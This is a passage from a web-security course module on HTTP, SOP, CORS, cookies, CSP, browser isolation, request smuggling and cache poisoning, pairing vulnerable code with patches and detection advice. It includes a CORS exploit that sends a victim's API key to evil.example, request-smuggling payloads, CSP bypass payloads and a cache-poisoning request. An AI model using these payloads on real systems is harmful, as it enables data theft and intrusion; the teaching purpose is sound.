# Module 06 — Web Fundamentals for Attackers

> Almost every web vulnerability is a disagreement. A browser and a server disagree about which origin a response belongs to. A proxy and an app disagree about where a request ends. A CDN and a framework disagree about what a URL means. You already know HTTP well enough to build things. This module teaches it well enough to reason about those disagreements byte by byte: the Same-Origin Policy and its escape hatches (CORS, cookies, `postMessage`), the headers that harden a page (CSP, HSTS, COOP/COEP), the browser's process model, and the two classic "two parsers disagree" bug classes: request smuggling and web cache poisoning/deception. Everything in Modules 07–12 builds on this.

## Learning objectives
By the end of this module you will be able to:
- **Explain** HTTP/1.1 message framing (`Content-Length` versus `Transfer-Encoding`) and how HTTP/2 changes it, well enough to derive CL.TE and TE.CL smuggling from first principles.
- **Explain** the Same-Origin Policy precisely: what an origin is, what a site is, and which operations SOP blocks (reads) and which it does not (most writes and embeds).
- **Exploit** a reflected-Origin CORS policy and a `null`-origin allowlist, and **patch** them with an exact-match allowlist and `Vary: Origin`.
- **Design** cookie attributes (`Secure`, `HttpOnly`, `SameSite`, `Domain`, `Path`, `__Host-`/`__Secure-` prefixes) for a real application, and explain what each one does and does not stop.
- **Design** a strict CSP using nonces and `strict-dynamic`, and **explain** common bypasses: JSONP endpoints, allowlisted CDNs, `base-uri`, and script gadgets.
- **Explain** browser process isolation, Site Isolation, and why Spectre forced COOP/COEP and CORP.
- **Exploit** web cache deception against a toy CDN and **patch** both the origin and the cache.
- **Detect** URL-parser differentials, smuggling and cache abuse from logs.

## Prerequisites
- Module 02 (networking: TCP, TLS, DNS) and Module 01 (threat modeling).
- Python 3.10+, `curl`. Optional: Burp Suite Community or OWASP ZAP to watch raw traffic. All labs run on the standard library only.

---

## 1. Mental model: the web is a federation of parsers

As an engineer you think of a web request as "client calls server". A security engineer sees a chain of independent parsers, each with its own idea of where a message starts, ends, which host it belongs to, and who may see the answer.

```
  ┌──────────── Browser (the policy enforcer) ─────────────┐
  │  Tab: https://evil.example        Tab: https://bank.example
  │  ┌──────────────────┐             ┌──────────────────┐
  │  │ JS heap, DOM     │  SOP wall   │ JS heap, DOM     │
  │  │ (renderer proc A)│◄──────────► │ (renderer proc B)│
  │  └────────┬─────────┘             └────────┬─────────┘
  │           │  fetch / form / <img> / nav    │
  │  ┌────────▼─────────────────────────────────▼────────┐
  │  │ Network service: cookie jar (SameSite),            │
  │  │ CORS checks, CORB/ORB, HSTS, mixed content         │
  │  └────────────────────────┬───────────────────────────┘
  └───────────────────────────┼───────────────────────────────┘
                              │ TLS
          ┌───────────────────▼────────────────────┐
          │ CDN / cache   (parses URL, picks key)   │  parser #1
          └───────────────────┬────────────────────┘
          ┌───────────────────▼────────────────────┐
          │ Load balancer / reverse proxy           │  parser #2 (framing!)
          └───────────────────┬────────────────────┘
          ┌───────────────────▼────────────────────┐
          │ App server / framework router           │  parser #3
          └───────────────────┬────────────────────┘
                    URL fetchers, SSRF (Module 10)    parser #4 ...
```

Three ideas cover most of this module:

1. **The browser is the only party that enforces SOP, CORS, SameSite and CSP.** The server *declares* a policy in headers. The browser *enforces* it. Attacks either trick the browser (using a sanctioned escape hatch) or skip it altogether (`curl` ignores CORS, so CORS never protects a server from direct requests).
2. **SOP mostly protects reads, not writes.** A page on `evil.example` can *send* a form POST to `bank.example` with cookies attached, subject to SameSite. It cannot *read* the answer. CSRF lives in that gap (Module 08).
3. **Every pair of parsers that disagree is a potential bug.** Framing differentials lead to request smuggling. URL differentials lead to SSRF bypasses, cache deception, and auth bypasses. Origin-string differentials lead to CORS bypasses.

> **Interview tip:** When asked "what is the same-origin policy?", don't stop at "scheme, host and port must match". Say what it *restricts*: cross-origin **reads** of responses, DOM access and storage. Say what it *allows*: cross-origin writes (forms, navigations) and embeds (`<img>`, `<script>`, `<iframe>`). Then name the opt-outs: CORS and `postMessage`. That answer signals real understanding.

---

## 2. HTTP semantics that matter for security

### 2.1 How it works: the message on the wire

An HTTP/1.1 request is text up to the blank line, then an optional body:

```
POST /transfer?x=1 HTTP/1.1\r\n          ← request-line: method SP request-target SP version
Host: bank.example\r\n                   ← required in 1.1; picks the virtual host
Cookie: session=abc\r\n
Content-Type: application/x-www-form-urlencoded\r\n
Content-Length: 21\r\n                   ← body framing, option A
\r\n                                     ← end of headers
to=mallory&amount=100                    ← exactly 21 bytes of body
```

Security-relevant semantics (RFC 9110):

| Concept | Rule | Why attackers care |
|---|---|---|
| Safe methods | GET, HEAD, OPTIONS and TRACE "should not" change state | Apps that change state on GET are CSRF-able even with `SameSite=Lax`, because Lax allows top-level GET navigations |
| Idempotent | PUT and DELETE can be repeated | Retries by proxies can double-apply non-idempotent POSTs |
| `Host` | Chooses the virtual host. Apps often use it to build absolute URLs | Host-header injection leads to password-reset poisoning and cache poisoning |
| `X-Forwarded-*` | Not standard; `Forwarded` (RFC 7239) is | Trusting them from untrusted hops leads to IP spoofing that defeats rate limits (Module 11) |
| Status 3xx + `Location` | Client re-requests | Open redirects (Module 08), SSRF redirect bypasses (Module 10) |
| Headers are case-insensitive | Duplicates are folded with a comma for list headers | Different handling of duplicate `Content-Length`, `Host` or `Authorization` across tiers is a differential |

### 2.2 Message framing: the root of request smuggling

How does a server know where a body ends? RFC 9112 §6 defines it:

1. If `Transfer-Encoding: chunked` is present, the body is a series of `<hex-size>\r\n<data>\r\n` chunks ending with `0\r\n\r\n`. **`Content-Length` must then be ignored**, and a server should treat the message as an error or remove CL.
2. Otherwise, `Content-Length` gives the byte count.
3. HTTP/1.1 connections are reused (keep-alive), and front-ends **pipeline many users' requests over one back-end connection**.

When the front-end and back-end disagree about the body length, the leftover bytes become the *start of the next request* on that shared connection, and the next request belongs to some other user. That is HTTP request smuggling.

### 2.3 URL parsing differentials

A URL looks simple until two libraries parse it. The WHATWG URL Standard (what browsers use) and RFC 3986 (what many server libraries use) disagree on many inputs:

```
http://evil.example\@good.example/       WHATWG: '\' is a path separator for special schemes → host = evil.example
                                         RFC 3986 parser: userinfo = "evil.example\" → host = good.example
http://good.example#@evil.example/       host = good.example ('#' starts the fragment)
http://good.example%2F@evil.example/     host = evil.example; "good.example/" is URL-decoded *userinfo*
http://127.1/ , http://2130706433/       inet_aton shorthands for 127.0.0.1 (Module 10)
http://[::ffff:127.0.0.1]/               IPv4-mapped IPv6 loopback
HTTP://GOOD.EXAMPLE./                    trailing dot: a different string, same DNS name
/\evil.example                           browsers treat as //evil.example (protocol-relative) → open redirect
```

Where this bites:
- **Allowlist checks** ("is the redirect target on our domain?") run on one parser, and the fetch or navigation runs on another.
- **Path normalization**: `/static/..%2fadmin`, `/admin;foo`, `/admin/.`, `//admin`, and Unicode normalization (`/ａdmin`). A proxy normalizes one way and the app another, so an ACL on the proxy can be bypassed.

> **Pitfall:** Validating a URL with a regex and then fetching it with a library is a differential by construction. Parse **once**, using the same parser that will perform the action, then validate the *parsed components* (scheme, host, port). Never validate the string.

**Vulnerable**
```python
# "only allow redirects to our domain"
def safe_redirect(url):
    if url.startswith("https://bank.example"):        # string check
        return redirect(url)
# https://bank.example.evil.com/      → passes
# https://bank.example@evil.com/      → passes, browser goes to evil.com
```
**Patched**
```python
from urllib.parse import urlsplit
ALLOWED_HOSTS = {"bank.example", "www.bank.example"}
def safe_redirect(url):
    u = urlsplit(url)
    if u.scheme == "https" and u.hostname in ALLOWED_HOSTS and u.username is None and u.port in (None, 443):
        return redirect(url)
    if url.startswith("/") and not url.startswith(("//", "/\\")):   # relative paths only
        return redirect(url)
    abort(400)
```
*Why it works:* the decision is made on the parsed hostname, and userinfo is rejected, which removes the `@` trick. *What it does not cover:* if the browser parses the URL differently from `urlsplit` (backslashes, tabs and newlines are stripped by WHATWG), a residual differential remains. Rejecting any URL containing `\`, control characters or whitespace closes most of that gap.

**How to detect it in production:** log the parsed host alongside the raw URL for every redirect and outbound fetch. Alert when the raw string contains `@`, `\`, `%2f`, `%00` or a trailing dot.

---

## 3. Cookies, in detail

### 3.1 How it works

```
Set-Cookie: __Host-sid=8f2c...; Path=/; Secure; HttpOnly; SameSite=Lax; Max-Age=3600
            └──prefix─┘         └path┘ └https┘ └no JS┘    └cross-site┘
```

| Attribute | Mechanism | Stops | Does NOT stop |
|---|---|---|---|
| `Secure` | Sent only over HTTPS; since 2016–17 browsers also refuse to let http:// pages *set* Secure cookies | Passive sniffing, active MITM reading the cookie | MITM *writing* a non-Secure cookie of the same name (cookie tossing), so use `__Host-` |
| `HttpOnly` | Invisible to `document.cookie` | XSS *stealing* the session cookie | XSS *using* the session: it can still call `fetch('/api', {credentials:'include'})` as the user |
| `SameSite=Strict` | Never sent on cross-site requests, including top-level navigations | CSRF, cross-site leaks | Same-*site* attackers (a sibling subdomain), XSS |
| `SameSite=Lax` | Sent on cross-site *top-level navigations* with safe methods (GET). Default in Chromium when the attribute is missing | CSRF via POST, iframes, `fetch`, `<img>` | GET endpoints that change state; same-site attackers; Chrome's 2-minute "Lax+POST" window for cookies *without* an explicit SameSite |
| `SameSite=None` | Always sent (requires `Secure`) | nothing | — |
| `Domain=example.com` | Sent to example.com **and all subdomains** | — | Widens exposure: any compromised subdomain can read or overwrite it |
| (no Domain) | Host-only cookie | Subdomain reads | Subdomain *writes* of a same-named cookie with `Domain=example.com` (cookie tossing) |
| `Path=/x` | Sent only for paths under `/x` | **Not a security boundary** | Same-origin pages on other paths can read it through an iframe's `document.cookie` |
| `__Secure-` prefix | Browser rejects the cookie unless it is set with `Secure` from https | Downgrade/injection by http pages | — |
| `__Host-` prefix | Requires `Secure`, `Path=/`, and **no** `Domain` | Cookie tossing from sibling subdomains or MITM | XSS on the same host |

### 3.2 "Site" versus "origin"
- **Origin** = (scheme, host, port), for example `https://app.bank.example:443`.
- **Site** = scheme + registrable domain (eTLD+1 from the Public Suffix List), for example `https://bank.example`. `a.github.io` and `b.github.io` are **different sites**, because `github.io` is on the PSL.

SameSite is about *site*. SOP is about *origin*. So `https://blog.bank.example` is cross-origin but **same-site** with `https://app.bank.example`. An XSS or subdomain takeover on the blog defeats SameSite for the app. This is the most common misunderstanding of SameSite.

### 3.3 How it breaks: cookie tossing

```
attacker controls  http://forum.bank.example   (or any subdomain; or is a MITM on http)
  → Set-Cookie: sid=ATTACKER; Domain=bank.example; Path=/api
victim's browser now holds two "sid" cookies for app.bank.example:
  Cookie: sid=ATTACKER; sid=VICTIM       (longer Path sorts first)
server reads the first one → victim is now acting in the attacker's session
(login CSRF / session fixation, Module 09)
```
**Patch:** name the session cookie `__Host-sid`. A sibling cannot set a `__Host-` cookie for your host, because `Domain` is forbidden, and a non-Secure context cannot set it at all.

> **In production:** Use `__Host-` + `Secure` + `HttpOnly` + `SameSite=Lax` (or `Strict` for high-risk apps) as the default session cookie. Never scope session cookies with `Domain=` unless you must share sessions across subdomains, and if you do, treat every subdomain as part of your trusted computing base.

---

## 4. The Same-Origin Policy

### 4.1 How it works
Two URLs are same-origin if and only if scheme, host and port are all equal (`https://a.com` ≠ `http://a.com` ≠ `https://a.com:8443`). SOP then governs three things:

```
                         same-origin   cross-origin
DOM access (iframe.contentWindow.document)   ✔        ✘  (only location/postMessage/close/...)
Read a fetch/XHR response                    ✔        ✘  unless CORS allows
Storage: localStorage, IndexedDB, cookies*   ✔        ✘  (*cookies follow their own, looser rules)
Send a request (form POST, img, script src)  ✔        ✔  ← the write gap: CSRF
Embed (img, script, css, iframe, media)      ✔        ✔  ← the embed gap: JSONP, XSSI, CSS leaks
Navigate (top-level, window.open)            ✔        ✔
```

The "embed" column is why `<script src="https://api.example/user.js">` was a data leak (XSSI) and why JSONP exists. A script can be executed cross-origin; it simply cannot be *read* as text.

### 4.2 Opaque origins and `null`
Sandboxed iframes without `allow-same-origin`, `data:` URLs, some redirect chains and `file:` pages have an **opaque origin**, which serializes as the string `"null"`. Each opaque origin is unique and equal to nothing, but the *string* `"null"` is the same for all of them. Allowlisting `null` in CORS therefore allowlists every attacker who can make a sandboxed iframe.

### 4.3 Escape hatches
- `document.domain` (deprecated; Chrome now ignores it unless origin-keyed agent clustering is disabled): two subdomains can set it to a common parent and become same-origin.
- `postMessage` (Module 08): an explicit message channel. Bugs come from not checking `event.origin` on receive, or sending to `"*"`.
- **CORS**: the server opts in to cross-origin *reads*.

---

## 5. CORS in full detail

### 5.1 How it works

CORS is a *relaxation* of SOP that the server opts into with response headers. The browser sends `Origin` and decides whether JS may read the response.

**Simple requests** (no preflight): method GET, HEAD or POST, only CORS-safelisted headers, and Content-Type one of `application/x-www-form-urlencoded`, `multipart/form-data` or `text/plain`. These are exactly the requests an HTML form could already send in 1999, so CORS adds no new *sending* power.

```
evil page JS                     browser                           api.bank.example
fetch(url,{credentials:'include'})
        ─────────────────────►  attach cookie (if SameSite allows)
                                Origin: https://evil.example ──────► processes request!
                                                         ◄────────── 200 + ACAO: ?  ACAC: ?
                                CORS check:
                                  ACAO == "https://evil.example" (exactly)?
                                  ACAC == "true" (credentials mode include)?
                   ◄─────────── yes → JS gets body     no → TypeError, body discarded
```

**Preflighted requests** (anything else: PUT/DELETE, `Content-Type: application/json`, custom headers like `Authorization` or `X-Requested-With`):

```
browser ── OPTIONS /api/account ───────────────────────────────►
           Origin: https://app.example
           Access-Control-Request-Method: PUT
           Access-Control-Request-Headers: content-type,x-csrf
        ◄─ 204 ────────────────────────────────────────────────
           Access-Control-Allow-Origin: https://app.example
           Access-Control-Allow-Credentials: true
           Access-Control-Allow-Methods: PUT
           Access-Control-Allow-Headers: content-type, x-csrf
           Access-Control-Max-Age: 600          ← preflight cache
browser ── PUT /api/account  (only now, with cookies) ─────────►
        ◄─ 200 + ACAO + ACAC  (CORS check again on the real response)
```

The **CORS check** (Fetch spec §4.10), which `browser_sim.py` in Lab 1 implements:
1. Exactly one `Access-Control-Allow-Origin` value must be present.
2. If credentials mode is not `include` and ACAO is `*`, pass.
3. ACAO must equal the request's serialized origin **byte for byte**.
4. If credentials mode is `include`, `Access-Control-Allow-Credentials` must be exactly `true`.

The rule that makes CORS safe by default: **`*` cannot be combined with credentials.** The spec forbids it so that a lazy `*` can only expose public data. Developers who need credentials then "fix the CORS error" by reflecting `Origin`, and that is the vulnerability.

### 5.2 How it breaks

| Bug | Vulnerable logic | Bypass |
|---|---|---|
| Reflected origin | `ACAO = request.Origin; ACAC = true` | Any site reads private data (Lab 1) |
| `null` allowlisted | `if origin in ["null", "https://app"]` | Sandboxed iframe: `<iframe sandbox="allow-scripts" srcdoc="<script>fetch(...)</script>">` |
| Prefix match | `origin.startswith("https://app.bank.example")` | `https://app.bank.example.evil.com` |
| Suffix match | `origin.endswith("bank.example")` | `https://evilbank.example` |
| Unescaped regex | `re.match(r"https://.*bank.example", o)` | `https://bankXexample.evil` (`.` matches any character); missing `$` anchor |
| Trusting all subdomains | `endswith(".bank.example")` | Any XSS or subdomain takeover on any subdomain becomes full API read |
| Trusting http origins | `http://app.bank.example` allowed | A MITM on http injects script into that origin |
| Missing `Vary: Origin` | ACAO computed per-request but cached | Cache serves `ACAO: https://app` to others (DoS) or attacker's ACAO to victims |
| `Allow-Headers` reflected | Echo `Access-Control-Request-Headers` | Allows `Authorization` from any origin when combined with reflected origin |

**Vulnerable** (from `labs/cors-reflected-origin/vulnerable/server.py`)
```python
def add_cors_headers(self):
    origin = self.headers.get("Origin")
    if origin:
        self.send_header("Access-Control-Allow-Origin", origin)   # trusts everyone
        self.send_header("Access-Control-Allow-Credentials", "true")
```

**Exploit** (served from the attacker's page while the victim is logged in)
```html
<iframe sandbox="allow-scripts" srcdoc="
<script>
fetch('https://api.bank.example/api/account', {credentials: 'include'})
  .then(r => r.json())
  .then(d => fetch('https://evil.example/log?k=' + d.api_key));
</script>"></iframe>
```
The sandboxed iframe sends `Origin: null`, which also defeats servers that only allowlist `null` "for local development".

**Patched**
```python
ALLOWED_ORIGINS = frozenset({"https://app.bank.example"})
def add_cors_headers(self):
    self.send_header("Vary", "Origin")
    origin = self.headers.get("Origin")
    if origin is not None and origin in ALLOWED_ORIGINS:
        self.send_header("Access-Control-Allow-Origin", origin)
        self.send_header("Access-Control-Allow-Credentials", "true")
```

**Why the patch works:** the browser's comparison is exact-string. An exact-string set on the server mirrors it with no parsing ambiguity. `Vary: Origin` keeps caches honest.
**What it doesn't cover:** CSRF (requests are still *sent*), XSS on an allowlisted origin, and non-browser clients (CORS is not authentication).

**How to detect it in production:**
- Scan: for every route, send `Origin: https://canary.invalid` and `Origin: null`, and alert if either is echoed.
- Logs: authenticated requests with a non-allowlisted `Origin` header on JSON endpoints.
- Code: grep for `Access-Control-Allow-Origin` set from a variable; Semgrep rule in Module 12.

> **Pitfall:** "We use bearer tokens in `Authorization`, so CORS doesn't matter." It matters less, because the browser does not auto-attach those tokens. But if the token sits in `localStorage` and the API reflects origins, XSS on *any* allowlisted origin still reaches it. And many "token" APIs quietly also accept a cookie.

### 5.3 Private Network Access
Chrome's Private Network Access (formerly CORS-RFC1918) sends a preflight with `Access-Control-Request-Private-Network: true` before a public site can request a private IP (`192.168.0.1`, `127.0.0.1`). The device must answer `Access-Control-Allow-Private-Network: true`. This is aimed at drive-by attacks on routers and on localhost dev servers. Rollout has been gradual and has been reworked into a permission-prompt model, so don't rely on it as your only defense for local services. Bind to localhost **and** require auth.

---

## 6. Content Security Policy

### 6.1 How it works
CSP is a response header that tells the browser which sources of script, style, frames and so on a page may use. It is a **mitigation for XSS**, not a fix: it limits what injected markup can do.

A modern **strict CSP** (recommended by Google's CSP research, "CSP Is Dead, Long Live CSP!", Weichselbaum et al., CCS 2016):

```
Content-Security-Policy:
  script-src 'nonce-r4nd0mPerResponse' 'strict-dynamic' https: 'unsafe-inline';
  object-src 'none';
  base-uri 'none';
  frame-ancestors 'none';
  report-to csp-endpoint
```

How the browser evaluates `script-src` in this policy:
```
<script nonce="r4nd0mPerResponse" src="/app.js">   nonce matches            → RUN
<script src="/app.js">                             no nonce                 → BLOCK
<script>alert(1)</script>  (injected)              no nonce                 → BLOCK
app.js does: s=document.createElement('script');   'strict-dynamic': trust
             s.src='/chunk.js'; append(s)          propagates to scripts a
                                                   trusted script creates   → RUN
'unsafe-inline'                                    IGNORED when a nonce/hash is present (CSP2)
https:                                             IGNORED when 'strict-dynamic' is present (CSP3)
                                                   (backwards-compat fallbacks for older browsers)
```

Key properties:
- The **nonce must be unpredictable and unique per response** (≥128 bits from a CSPRNG). A static nonce is equivalent to `'unsafe-inline'`.
- `'strict-dynamic'` removes the need for host allowlists, which are the main source of bypasses.
- `object-src 'none'` kills plugin-based bypasses. `base-uri 'none'` stops `<base href=//evil>` from re-pointing relative script URLs.
- **Hashes** (`'sha256-...'`) work for static inline scripts and for static sites that cannot generate nonces.

### 6.2 How it breaks: bypasses

| Policy weakness | Bypass |
|---|---|
| `script-src 'self'` with a user-upload path or JSONP endpoint on self | `<script src="/api/jsonp?callback=alert(1)//">` |
| Allowlisted CDN (`https://cdnjs.cloudflare.com`) | Load an old AngularJS and use template injection: `<div ng-app>{{constructor.constructor('alert(1)')()}}</div>` |
| `'unsafe-inline'` without nonce | No protection against inline injection at all |
| `'unsafe-eval'` | Injected data that reaches `eval`, `setTimeout(string)` or `Function()` |
| Missing `base-uri` | `<base href="https://evil/">` turns `<script nonce=.. src="app.js">` into evil's script |
| Nonce reflected in a cacheable page, or static nonce | Attacker reads the nonce and reuses it |
| Dangling markup with nonce theft | `<script src=//evil/x?` swallows the next nonce'd tag (mostly fixed by browsers hiding `nonce` attribute) |
| Script gadgets in frameworks | Libraries that turn `data-*` attributes into code (Lekies et al., CCS 2017) |
| Only `Content-Security-Policy-Report-Only` | Reports, never blocks |

> **Interview tip:** Asked "does CSP prevent XSS?", say: no. It reduces exploitability of XSS. The fix for XSS is contextual output encoding (Module 08). A strict nonce + `strict-dynamic` policy defeats most injected-script payloads, but not HTML injection used for phishing, dangling-markup data theft, or script gadgets in an already-trusted library.

### 6.3 Vulnerable → patched policy
```
# Vulnerable: host allowlist + unsafe-inline (common in the wild)
Content-Security-Policy: script-src 'self' 'unsafe-inline' https://cdn.jsdelivr.net https://www.google.com

# Patched: nonce-based strict CSP
Content-Security-Policy: script-src 'nonce-{{nonce}}' 'strict-dynamic'; object-src 'none'; base-uri 'none'; frame-ancestors 'self'
```
```python
# per-response nonce (Python)
nonce = base64.b64encode(os.urandom(18)).decode()
resp.headers["Content-Security-Policy"] = f"script-src 'nonce-{nonce}' 'strict-dynamic'; object-src 'none'; base-uri 'none'"
html = render("page.html", csp_nonce=nonce)  # template: <script nonce="{{ csp_nonce }}">
```
**How to detect it in production:** deploy as `Content-Security-Policy-Report-Only` first, collect `report-to` violations, fix legitimate violations, then enforce. In steady state, a spike of `script-src` violations from many users on one page often means an XSS in the wild.

---

## 7. Security headers: a field guide

| Header | Value you want | What it does | Notes |
|---|---|---|---|
| `Strict-Transport-Security` | `max-age=63072000; includeSubDomains; preload` | Browser refuses http:// for the host; kills SSL-stripping | `preload` is hard to undo. `includeSubDomains` breaks http-only subdomains |
| `Content-Security-Policy` | strict nonce policy (§6) | XSS mitigation, clickjacking (`frame-ancestors`) | Use `report-to` |
| `X-Frame-Options` | `DENY` | Legacy clickjacking protection | Superseded by `frame-ancestors`, but harmless to send |
| `X-Content-Type-Options` | `nosniff` | Stops MIME sniffing: a `text/plain` upload can't run as script; enables CORB/ORB | Always send |
| `Referrer-Policy` | `strict-origin-when-cross-origin` (default) or `no-referrer` | Keeps tokens in URLs from leaking via Referer | Never put secrets in URLs anyway |
| `Cross-Origin-Opener-Policy` | `same-origin` | Severs `window.opener` with cross-origin popups; isolates the browsing context group | Required for `crossOriginIsolated` |
| `Cross-Origin-Embedder-Policy` | `require-corp` or `credentialless` | Page may only load subresources that opt in (CORP/CORS) | With COOP: enables SharedArrayBuffer and high-res timers |
| `Cross-Origin-Resource-Policy` | `same-origin` / `same-site` | Stops other sites embedding your resource (`<img>`, `<script>`) cross-origin | Defends against Spectre-style reads of your responses |
| `Permissions-Policy` | `camera=(), geolocation=()` | Disables powerful features for the page and its iframes | |
| `Cache-Control` | `no-store` on personalised responses | Stops shared caches and the back/forward cache from storing secrets | See §10 |
| `Set-Cookie` | `__Host-`, `Secure`, `HttpOnly`, `SameSite` | §3 | |

Headers to **remove**: `Server` and `X-Powered-By` version banners (minor). Avoid `X-XSS-Protection: 1; mode=block`. The XSS Auditor it controlled was removed from browsers because it created cross-site leaks. Send `0` or omit it.

---

## 8. The browser process model and Site Isolation

### 8.1 How it works
Modern Chromium splits the browser into processes:

```
┌──────────────────────── Browser process (privileged) ───────────────────────┐
│ UI, navigation, cookie jar, storage, permission decisions, IPC broker        │
└──────┬──────────────────────┬──────────────────────┬─────────────────────────┘
       │ Mojo IPC             │                      │
┌──────▼──────┐  ┌────────────▼──────────┐  ┌────────▼─────────┐  ┌───────────┐
│ Renderer    │  │ Renderer              │  │ Renderer          │  │ Network   │
│ site A      │  │ site B (iframe in A!) │  │ site C            │  │ service   │
│ sandboxed   │  │ sandboxed             │  │ sandboxed         │  │ GPU proc  │
│ Blink + V8  │  │ Blink + V8            │  │ Blink + V8        │  │ ...       │
└─────────────┘  └───────────────────────┘  └───────────────────┘  └───────────┘
```

- **Renderers are sandboxed** (seccomp-bpf on Linux, restricted tokens on Windows). A V8 bug gives code execution in a renderer, but the attacker then needs a *second* bug (sandbox escape) to reach the OS. Exploit chains are priced accordingly.
- **Site Isolation** (Chrome 67+, desktop default): each *site* gets its own renderer process, **including cross-site iframes** (out-of-process iframes). Before this, `evil.example` and an embedded `bank.example` iframe shared one address space.
- **The browser process enforces** that a renderer for site A can only ask for site A's cookies and storage ("site locking"). A compromised renderer cannot simply request bank's cookies.

### 8.2 How it breaks: Spectre
Spectre (2018) showed that JavaScript can read *any memory in its own process* through speculative-execution side channels and high-resolution timers. Consequences:
- SOP enforced *inside* a process is not a security boundary against speculative reads. The only robust boundary is the **process**.
- So: Site Isolation; **CORB/ORB** (Opaque Response Blocking), which keeps cross-origin HTML/JSON/XML that a page tries to load as `<img>`/`<script>` from ever entering the attacker's renderer; and `SharedArrayBuffer` gated behind **cross-origin isolation** (COOP `same-origin` + COEP `require-corp`), because SAB enables precise timers.
- **CORP** lets a resource opt out of being loaded cross-site at all.

> **In production:** For pages with highly sensitive data, send `Cross-Origin-Opener-Policy: same-origin`, `Cross-Origin-Resource-Policy: same-origin` on API responses, and `X-Content-Type-Options: nosniff` with correct Content-Types so ORB can classify and block them.

### 8.3 XS-Leaks in one paragraph
Even with SOP, a cross-origin page can observe *side effects*: whether a load fired `onload` or `onerror`, timing, frame count (`win.length`), cache-probing, or whether a redirect happened. Those observations leak bits such as "is the user logged in?" or "does a search for X return results?". Defenses: `SameSite` cookies, COOP, CORP, Fetch Metadata request headers (`Sec-Fetch-Site`, `Sec-Fetch-Mode`, `Sec-Fetch-Dest`) used in a server-side **Resource Isolation Policy**:

```python
def resource_isolation_policy(req):
    site = req.headers.get("Sec-Fetch-Site")
    if site in (None, "same-origin", "same-site", "none"):
        return True                                    # old browsers / same-site / user-typed
    if req.headers.get("Sec-Fetch-Mode") == "navigate" and req.method == "GET" \
       and req.headers.get("Sec-Fetch-Dest") not in ("object", "embed"):
        return True                                    # allow plain cross-site links
    return False                                       # block cross-site subresource/POST
```

---

## 9. HTTP request smuggling

### 9.1 How it works
A front-end (load balancer, CDN or WAF) and a back-end share a pool of keep-alive TCP connections. Requests from many users are written one after another onto the same connection. Each tier independently decides where each request ends. If they disagree, an attacker can make the back-end see a request **prefix** that gets glued onto the *next* user's request.

### 9.2 CL.TE: front-end uses Content-Length, back-end uses Transfer-Encoding

```
POST / HTTP/1.1\r\n
Host: shop.example\r\n
Content-Length: 37\r\n                      ← front-end: body is 37 bytes, forwards all of it
Transfer-Encoding: chunked\r\n              ← back-end: body is chunked
\r\n
0\r\n                                       ← back-end: chunk size 0 → body ends HERE
\r\n
GET /admin HTTP/1.1\r\n                     ← back-end: this is the START of the next request
X-Ignore: X                                 ← (no CRLF: the victim's request line gets appended)
```
The next victim's request on that connection, `GET /home HTTP/1.1\r\nCookie: victim...`, is appended, so the back-end sees:
```
GET /admin HTTP/1.1
X-Ignore: XGET /home HTTP/1.1          ← victim's request line swallowed into a junk header
Cookie: victim-session                 ← victim's cookies now authenticate the attacker's /admin request
```

### 9.3 TE.CL: front-end uses Transfer-Encoding, back-end uses Content-Length
```
POST / HTTP/1.1\r\n
Host: shop.example\r\n
Content-Length: 4\r\n                       ← back-end: body = "5c\r\n" (4 bytes)
Transfer-Encoding: chunked\r\n              ← front-end: reads chunks until 0
\r\n
5c\r\n                                      ← chunk of 0x5c bytes:
GPOST / HTTP/1.1\r\n                        ←   back-end: this is a NEW request
Content-Type: application/x-www-form-urlencoded\r\n
Content-Length: 15\r\n
\r\n
x=1\r\n
0\r\n
\r\n
```

### 9.4 TE.TE: obfuscating Transfer-Encoding
Both tiers support TE, but one can be made to ignore it with header obfuscation:
```
Transfer-Encoding: xchunked
Transfer-Encoding : chunked          (space before colon)
Transfer-Encoding: chunked
Transfer-Encoding: x                 (duplicate; which one wins?)
Transfer-Encoding:\tchunked
X: X\nTransfer-Encoding: chunked     (bare LF)
```

### 9.5 HTTP/2 downgrade smuggling (H2.CL, H2.TE)
HTTP/2 frames carry their own length, so H2 end-to-end can't be smuggled this way. But front-ends commonly **downgrade** to HTTP/1.1 toward the back-end. If the front-end passes through a client-supplied `content-length` or `transfer-encoding` header, or lets CRLF through in an H2 header value (H2 headers are binary, so `\r\n` is just a byte), it rewrites them into a malformed HTTP/1.1 stream. Kettle, "HTTP/2: The Sequel is Always Worse" (Black Hat USA 2021).

### 9.6 Impact
- Bypass front-end access controls (`/admin` blocked at the edge but reachable via the smuggled prefix).
- Capture other users' requests, including cookies, by smuggling a request whose body gets the victim's request appended and stored (e.g. a "post comment" endpoint).
- Poison the response queue: the victim receives the response meant for the attacker's smuggled request, which can be turned into cache poisoning.

### 9.7 Patched configuration (defense)
- Use **HTTP/2 or HTTP/3 end-to-end** to the back-end where possible.
- Front-end: **reject** (not normalize) any request with both CL and TE, multiple CLs, an obfuscated TE, or CR/LF/NUL in H2 header values. Modern nginx, HAProxy and Envoy do much of this by default; old or custom proxies often don't.
- Back-end: same strict parsing. Close the connection after any framing error.
- Disable back-end connection reuse if you must run an untrusted mix (big performance cost).

**How to detect it in production:** look for requests with both `Content-Length` and `Transfer-Encoding`, 400s caused by framing errors at the back-end, back-end request lines that begin with an odd method (`GPOST`), and responses delivered to the wrong session (user reports "I saw someone else's page"). Tools: Burp's HTTP Request Smuggler extension, `smuggler.py`.

> **Pitfall:** Smuggling probes can corrupt **real users'** requests on shared connections. Only test systems you own, during a maintenance window, using timing-based detection first.

---

## 10. Web cache poisoning and web cache deception

Both bugs are differentials between the **cache key** (what the cache thinks identifies a response) and the **response inputs** (everything the origin actually used to build it).

```
                    ┌────── inputs used by the origin ──────┐
   request ───────► │ method, path, query, Host, Cookie,     │
                    │ X-Forwarded-Host, Accept-Language, ... │
                    └───────────┬────────────────────────────┘
   cache key =      method + Host + path + query   (typical)
   UNKEYED inputs = everything else  ← poisoning lives here
```

### 10.1 Cache poisoning (attacker → many victims)
The attacker sends a request whose **unkeyed** input changes the response in a harmful way, then gets that response cached under a key that normal users request.

```
GET /static/app.js HTTP/1.1
Host: shop.example
X-Forwarded-Host: evil.example          ← unkeyed, but the app uses it:
                                          <script src="https://evil.example/static/lib.js">
→ cached as "shop.example/static/app.js" → every visitor loads attacker JS
```
Other classic unkeyed inputs: `X-Forwarded-Scheme` (redirect loops, i.e. DoS), `X-Original-URL`/`X-Rewrite-URL` (path override), unkeyed query parameters (`utm_*` stripped from the key but reflected), fat GET bodies, and parameter cloaking via `;` versus `&` parsing differences. Kettle, "Practical Web Cache Poisoning" (2018) and "Web Cache Entanglement" (2020).

